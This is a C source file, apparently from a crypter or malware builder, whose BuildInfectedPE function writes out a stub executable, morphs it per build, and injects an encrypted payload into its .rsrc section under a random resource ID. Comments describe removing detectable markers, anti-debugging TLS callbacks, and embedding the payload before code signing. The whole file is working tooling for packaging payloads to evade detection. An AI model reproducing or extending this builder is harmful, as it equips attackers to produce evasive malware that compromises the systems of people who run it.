#include "PeBuilder.h"
#include "StubMorph.h"
#include <stdio.h>
#include <string.h>
#include <wincrypt.h>

#pragma comment(lib, "Advapi32.lib")

BOOL ReadFileToBuffer(const char* filePath, BYTE** outBuffer, DWORD* outSize) {
    HANDLE hFile = CreateFileA(filePath, GENERIC_READ, FILE_SHARE_READ, NULL, OPEN_EXISTING, FILE_ATTRIBUTE_NORMAL, NULL);
    if (hFile == INVALID_HANDLE_VALUE) return FALSE;

    DWORD fileSize = GetFileSize(hFile, NULL);
    if (fileSize == INVALID_FILE_SIZE || fileSize == 0) {
        CloseHandle(hFile);
        return FALSE;
    }

    *outBuffer = (BYTE*)HeapAlloc(GetProcessHeap(), HEAP_ZERO_MEMORY, fileSize);
    if (!*outBuffer) {
        CloseHandle(hFile);
        return FALSE;
    }

    DWORD bytesRead;
    if (!ReadFile(hFile, *outBuffer, fileSize, &bytesRead, NULL) || bytesRead != fileSize) {
        HeapFree(GetProcessHeap(), 0, *outBuffer);
        *outBuffer = NULL;
        CloseHandle(hFile);
        return FALSE;
    }

    *outSize = fileSize;
    CloseHandle(hFile);
    return TRUE;
}

BOOL WriteBufferToFile(const char* filePath, const BYTE* inBuffer, DWORD inSize) {
    HANDLE hFile = CreateFileA(filePath, GENERIC_WRITE, 0, NULL, CREATE_ALWAYS, FILE_ATTRIBUTE_NORMAL, NULL);
    if (hFile == INVALID_HANDLE_VALUE) return FALSE;

    DWORD bytesWritten;
    BOOL bResult = WriteFile(hFile, inBuffer, inSize, &bytesWritten, NULL);
    
    CloseHandle(hFile);
    return bResult && (bytesWritten == inSize);
}

// Modern variant - embedding Payload as a Resource (.rsrc).
// Note: Authenticode hash covers .rsrc — payload must be embedded BEFORE signing.

BOOL BuildInfectedPE(const char* stubPath, const char* outputPath,
                     const BYTE* resourceBuffer, SIZE_T resourceSize)
{
    printf("[*] Preparing Output Image: %s\n", outputPath);

    // 1. Load stub.bin to memory so we can optionally patch it before writing.
    BYTE* pStubBuf    = NULL;
    DWORD stubBufSize = 0;
    if (!ReadFileToBuffer(stubPath, &pStubBuf, &stubBufSize)) {
        printf("[!] Error reading stub: %s  Error: %lu\n", stubPath, GetLastError());
        return FALSE;
    }

    // 2. --disable tls is a metadata flag now; the TLS callback always runs and
    //    only records detection (g_TlsDebugDetected).  This phase does not patch
    //    the TLS guard; StubMorph_Apply below still morphs the PE.

    // 2b. Per-build RT_RCDATA ID.  No marker patching: the Stub enumerates
    //     RT_RCDATA entries and takes the first numeric one, so no resource ID
    //     constant exists in the stub image.  A valid build contains exactly one.
    WORD  resourceId = 101;
    {
        BYTE rnd[2] = { 0 };
        HCRYPTPROV hProv = 0;
        if (CryptAcquireContextA(&hProv, NULL, NULL, PROV_RSA_FULL, CRYPT_VERIFYCONTEXT) &&
            CryptGenRandom(hProv, sizeof(rnd), rnd)) {
            resourceId = (WORD)(0x0100u + (((WORD)rnd[0] | ((WORD)rnd[1] << 8)) % 0x7E00u));
        } else {
            printf("[!] WARNING: CryptGenRandom failed for resource ID — falling back to 101\n");
        }
        if (hProv) CryptReleaseContext(hProv, 0);
        printf("[+] RT_RCDATA resource ID: %u (0x%04X)\n", resourceId, resourceId);
    }

    // 2c. Per-build safe PE morph (timestamp, section names, island NOPs).
    //     No marker patches exist: TLS is a runtime flag and the RT_RCDATA ID
    //     is found by enumeration, so morph has no tags to preserve.
    if (!StubMorph_Apply(pStubBuf, stubBufSize)) {
        printf("[!] WARNING: StubMorph_Apply failed — continuing with unmorphed stub\n");
    }

    // 3. Write (possibly patched) stub to output path.
    if (!WriteBufferToFile(outputPath, pStubBuf, stubBufSize)) {
        printf("[!] Error writing output file. Error: %lu\n", GetLastError());
        HeapFree(GetProcessHeap(), 0, pStubBuf);
        DeleteFileA(outputPath);   /* drop a partially written file */
        return FALSE;
    }
    HeapFree(GetProcessHeap(), 0, pStubBuf);

    if (!resourceBuffer || resourceSize == 0 || resourceSize > 0xFFFFFFFFu) {
        printf("[!] Invalid v2 resource package.\n");
        DeleteFileA(outputPath);
        return FALSE;
    }

    DWORD totalResourceSize = (DWORD)resourceSize;
    BYTE* resPayload = (BYTE*)HeapAlloc(GetProcessHeap(), HEAP_ZERO_MEMORY, totalResourceSize);
    if (!resPayload) {
        printf("[!] Error allocating memory for resource package.\n");
        DeleteFileA(outputPath);   /* do not leave a stub-only PE behind */
        return FALSE;
    }
    memcpy(resPayload, resourceBuffer, resourceSize);

    printf("[*] Beginning Resource Update for .rsrc injection...\n");
    printf("[*] v2 resource: %lu bytes (records + AEAD footer)\n", totalResourceSize);

    // 4. Open Resource Editor
    HANDLE hUpdate = BeginUpdateResourceA(outputPath, FALSE);
    if (!hUpdate) {
        printf("[!] Failed to open executable for Resource updates. Error: %lu\n", GetLastError());
        HeapFree(GetProcessHeap(), 0, resPayload);
        DeleteFileA(outputPath);   /* stub-only artifact must not survive */
        return FALSE;
    }

    // 5. Inject the payload as RT_RCDATA under the per-build integer ID
    printf("[*] Committing %lu bytes into RT_RCDATA ID %u...\n", totalResourceSize, resourceId);
    /* (LPCSTR) cast: CharacterSet=Unicode makes RT_* expand to LPWSTR; *A APIs want LPCSTR.
     * MAKEINTRESOURCE values are integer IDs in pointer form — safe either width. */
    if (!UpdateResourceA(hUpdate, (LPCSTR)RT_RCDATA, MAKEINTRESOURCEA(resourceId),
                         MAKELANGID(LANG_NEUTRAL, SUBLANG_NEUTRAL),
                         resPayload, totalResourceSize)) {
        printf("[!] Failed to inject payload into .rsrc section. Error: %lu\n", GetLastError());
        EndUpdateResourceA(hUpdate, TRUE); // Discard
        HeapFree(GetProcessHeap(), 0, resPayload);
        DeleteFileA(outputPath);   /* stub-only artifact must not survive */
        return FALSE;
    }

    // 6. Save file
    if (!EndUpdateResourceA(hUpdate, FALSE)) {
        printf("[!] Failed to save updated executable. Error: %lu\n", GetLastError());
        HeapFree(GetProcessHeap(), 0, resPayload);
        DeleteFileA(outputPath);   /* stub-only artifact must not survive */
        return FALSE;
    }

    printf("[+] Payload seamlessly embedded into .rsrc section! Total resource size: %lu bytes\n", totalResourceSize);
    HeapFree(GetProcessHeap(), 0, resPayload);
    return TRUE;
}
